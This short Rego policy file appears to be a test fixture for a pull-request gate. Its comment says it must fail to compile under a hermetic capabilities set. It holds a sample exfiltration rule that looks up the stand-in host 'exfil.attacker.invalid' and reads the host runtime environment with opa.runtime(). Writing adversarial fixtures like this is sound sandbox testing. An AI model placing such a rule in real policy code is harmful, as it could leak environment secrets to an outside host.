package pr_gate

import rego.v1

# Adversarial policy attempting DNS lookup and host environment inspection.
# Must fail compilation under capabilities_hermetic.json (net.lookup_ip_addr and opa.runtime removed).
deny contains msg if {
	ips := net.lookup_ip_addr("exfil.attacker.invalid")
	rt := opa.runtime()
	count(ips) > 0
	msg := sprintf("leaked runtime env %v to %v", [rt, ips])
}
